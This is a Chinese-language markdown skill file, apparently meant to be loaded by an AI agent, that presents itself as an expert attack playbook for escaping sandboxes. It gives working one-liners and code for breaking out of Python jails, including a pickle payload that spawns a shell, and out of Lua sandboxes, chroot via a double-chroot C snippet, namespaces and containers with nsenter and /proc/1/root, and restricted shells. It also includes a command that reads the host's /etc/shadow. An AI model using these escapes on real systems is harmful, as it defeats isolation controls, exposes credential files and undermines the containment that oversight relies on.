---
name: sandbox-escape-techniques
description: >-
  已拿到受限执行环境时评估沙箱逃逸面时用：Python/JS 沙箱、seccomp、容器与解释器边界。
category: system
layer: technique
tags: [technique, system, sandbox, escape]
---

# 技能：沙箱逃逸 —— 专家攻击剧本

> **加载判据**：涵盖 Python、Lua、seccomp、chroot、Docker/容器以及浏览器沙箱场景的专家级沙箱逃逸技术。

## 1. 沙箱类型识别

| 沙箱类型 | 指标 | 典型场景 |
|---|---|---|
| Python 沙箱（pyjail） | 受限的 builtins、关键字过滤、可用 `exec`/`eval` | CTF、在线判题系统、Jupyter |
| Lua 沙箱 | 无 `os`、`io` 模块；受限的 metatable | 游戏脚本、配置 |
| seccomp | 系统调用过滤、`prctl(PR_SET_SECCOMP)` | CTF pwn、容器加固 |
| chroot | 改变的根文件系统、受限的 `/proc` 访问 | 传统隔离 |
| Docker/容器 | Namespace、cgroup、缩减的 capabilities | 云、微服务 |
| 浏览器（渲染器） | 操作系统级沙箱（Linux 上为 seccomp-bpf + namespace） | Chrome、Firefox |
| Namespace 隔离 | PID/mount/network/user namespace | 容器运行时 |
## 2. Python 沙箱逃逸（概述）

完整方法论参见 [PYTHON_SANDBOX_ESCAPE.md](./PYTHON_SANDBOX_ESCAPE.md)。

### 快速参考

| 技术 | 单行命令 |
|---|---|
| 子类遍历 | `().__class__.__bases__[0].__subclasses__()` → 找到 `os._wrap_close` → `__init__.__globals__['system']` |
| 恢复 import | `__builtins__.__import__('os').system('sh')` |
| getattr 绕过 | `getattr(getattr(__builtins__, '__imp'+'ort__'), '__call__')('os')` |
| chr 构造 | `eval(chr(95)+chr(95)+'import'+chr(95)+chr(95))` |
| Pickle 逃逸 | `pickle.loads(b"cos\nsystem\n(S'sh'\ntR.")` |
| Code object | 构造 `types.CodeType(...)`，然后用自定义字节码调用 `exec()` |
## 3. Lua 沙箱逃逸

### 绕过受限环境

```lua
-- 如果 debug 库可用：
debug.getinfo(1)                    -- 信息泄露
debug.getregistry()                 -- 访问全局 registry
debug.getupvalue(func, 1)           -- 读取闭包变量
debug.setupvalue(func, 1, new_val)  -- 覆盖 upvalue

-- 通过 debug 恢复 os 模块：
local getupvalue = debug.getupvalue
-- 遍历已知函数的 upvalue 以找到对 os/io 的引用

-- 如果 loadstring 可用：
loadstring("os.execute('sh')")()

-- 如果 string.dump 可用：
-- 导出函数字节码，打补丁，加载修改后的函数

-- 利用 metatable 逃逸：
-- 如果 rawset/rawget 被阻止但存在 __index/__newindex：
-- 伪造 metatable 链以访问受限全局变量
```

### Lua FFI 逃逸（LuaJIT）

```lua
-- LuaJIT FFI 提供 C 函数访问
local ffi = require("ffi")
ffi.cdef[[ int system(const char *command); ]]
ffi.C.system("sh")

-- 如果 require 被阻止但 ffi 已预加载：
-- 通过 package.loaded 或 debug.getregistry 找到 ffi
```## 4. chroot 逃逸

| 技术 | 条件 | 方法 |
|---|---|---|
| 打开指向真实根目录的 fd | 从 chroot 外部泄露的文件描述符 | `fchdir(leaked_fd)`，然后 `chroot(".")` |
| 双重 chroot | 进程在 chroot 内是 root | `mkdir("x"); chroot("x"); chdir("../../../..")` |
| TIOCSTI ioctl | 有终端访问（fd 0 是 TTY） | 通过 `ioctl(0, TIOCSTI, &c)` 向父 shell 注入按键 |
| `/proc` 访问 | `/proc` 挂载在 chroot 内 | `/proc/1/root/` → 访问真实根文件系统 |
| ptrace | CAP_SYS_PTRACE | 附加到 chroot 外的进程 |
| Mount namespace | 有特权 | 将真实根目录挂载进 chroot |

### 双重 chroot 逃逸

```c
// 必须在 chroot 内拥有 root 权限
mkdir("/tmp/escape", 0755);
chroot("/tmp/escape");          // 在旧 chroot 内创建新 chroot
// 原来的 CWD 现在位于新 chroot 之外
// 向上导航到真实根目录：
for (int i = 0; i < 100; i++) chdir("..");
chroot(".");                     // 现在位于真实根目录
execl("/bin/sh", "sh", NULL);
```## 5. 浏览器沙箱逃逸（概述）

### Chrome 沙箱架构（Linux）

```
渲染器进程：
  ├── seccomp-bpf（系统调用过滤）
  ├── PID namespace（隔离的 PID）
  ├── Network namespace（无直接网络访问）
  ├── Mount namespace（最小文件系统）
  └── 缩减的 capabilities（无 CAP_SYS_ADMIN 等）
```

### 逃逸向量

| 向量 | 描述 |
|---|---|
| Mojo IPC bug | 浏览器进程中 Mojo 接口处理器里的 UAF 或类型混淆 |
| 共享内存破坏 | 破坏渲染器与浏览器之间的共享内存段 |
| GPU 进程 bug | 利用 GPU 进程（沙箱较弱）作为跳板 |
| 内核利用 | 直接通过内核漏洞逃逸（绕过所有沙箱） |
| 信号处理 | 跨沙箱边界的信号传递中的竞态条件 |

### Mojo 接口攻击模式

```
1. 实现渲染器 RCE（通过 V8/Blink bug）
2. 从渲染器枚举可用的 Mojo 接口
3. 找到有漏洞的接口（消息处理中的 UAF、参数校验中的整数溢出）
4. 构造恶意 Mojo 消息 → 在浏览器进程中触发 bug
5. 浏览器进程无沙箱 → 获得完整系统访问权限
```## 6. Namespace 逃逸

### User Namespace 提权

```bash
# 如果允许创建 user namespace（非特权）：
unshare -Urm  # 创建新的 user + mount namespace，在其中以 root 运行
# 在 namespace 内：可以挂载、修改等
# 逃逸需要内核 bug 或配置错误
```

### PID Namespace 逃逸

```bash
# 如果 /proc 来自宿主机（容器配置错误）：
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
# 进入 init 进程的 namespace → 获得宿主机访问
```

### Mount Namespace 技巧

```bash
# 如果能通过 /proc/1/root 看到宿主机文件系统：
ls -la /proc/1/root/  # 宿主机根文件系统
cat /proc/1/root/etc/shadow  # 读取宿主机文件

# 如果可以挂载：
mount -t proc proc /proc
# 访问宿主机的 /proc 条目
```## 7. rbash / 受限 shell 逃逸

| 技术 | 方法 |
|---|---|
| vi/vim | `:!/bin/bash` 或 `:set shell=/bin/bash` 然后 `:shell` |
| less/more | `!/bin/bash` |
| awk | `awk 'BEGIN {system("/bin/bash")}'` |
| find | `find / -exec /bin/bash \;` |
| python/perl/ruby | `python -c 'import pty;pty.spawn("/bin/bash")'` |
| ssh | `ssh user@host -t /bin/bash` |
| 环境变量 | `export PATH=/usr/bin:/bin; /bin/bash` |
| cp | 将 `/bin/bash` 复制到允许的目录 |
| git | `git help config` → 然后在 pager 中执行 `!/bin/bash` |
| 编码 | `echo /bin/bash | base64 -d | sh` |
## 8. 决策树

```
是什么类型的沙箱？
├── Python 沙箱（pyjail）？
│   └── 参见 PYTHON_SANDBOX_ESCAPE.md
│       ├── __builtins__ 可用？→ 直接 import
│       ├── 子类遍历：().__class__.__bases__[0].__subclasses__()
│       ├── 关键字被过滤？→ 用 chr()/getattr() 构造
│       └── eval/exec 可用？→ 操纵 code object
│
├── Lua 沙箱？
│   ├── debug 库可用？→ getregistry/getupvalue
│   ├── FFI 可用（LuaJIT）？→ ffi.C.system()
│   ├── loadstring 可用？→ 加载任意代码
│   └── 全部受限？→ 利用 metatable 链
│
├── seccomp 过滤器？
│   └── 参见 SECCOMP_BYPASS.md
│       ├── 架构混淆（64 位中调用 32 位系统调用）
│       ├── 允许的系统调用 → ORW 链
│       ├── 允许 io_uring？→ 通过 io_uring 绕过
│       └── 允许 ptrace？→ 调试子进程
│
├── chroot jail？
│   ├── 在 chroot 内是 root？→ 双重 chroot 逃逸
│   ├── 有泄露的 fd？→ fchdir 到真实根目录
│   ├── 挂载了 /proc？→ 通过 /proc/1/root 访问
│   └── 有终端访问？→ TIOCSTI 注入
│
├── 容器 / Docker？
│   ├── 特权容器？→ 挂载宿主机、加载内核模块
│   ├── 挂载了 docker.sock？→ 通过 docker API 逃逸
│   ├── 参见 ../container-escape-techniques/SKILL.md
│   └── 内核利用 → 完整逃逸
│
├── 浏览器沙箱？
│   ├── 已实现渲染器 RCE？→ 针对 Mojo IPC 实现浏览器逃逸
│   ├── 可访问 GPU 进程？→ 沙箱较弱的跳板
│   └── 内核利用 → 完全绕过沙箱
│
└── 受限 shell（rbash）？
    └── 寻找任何交互式程序（vi、less、python、awk、git）
```
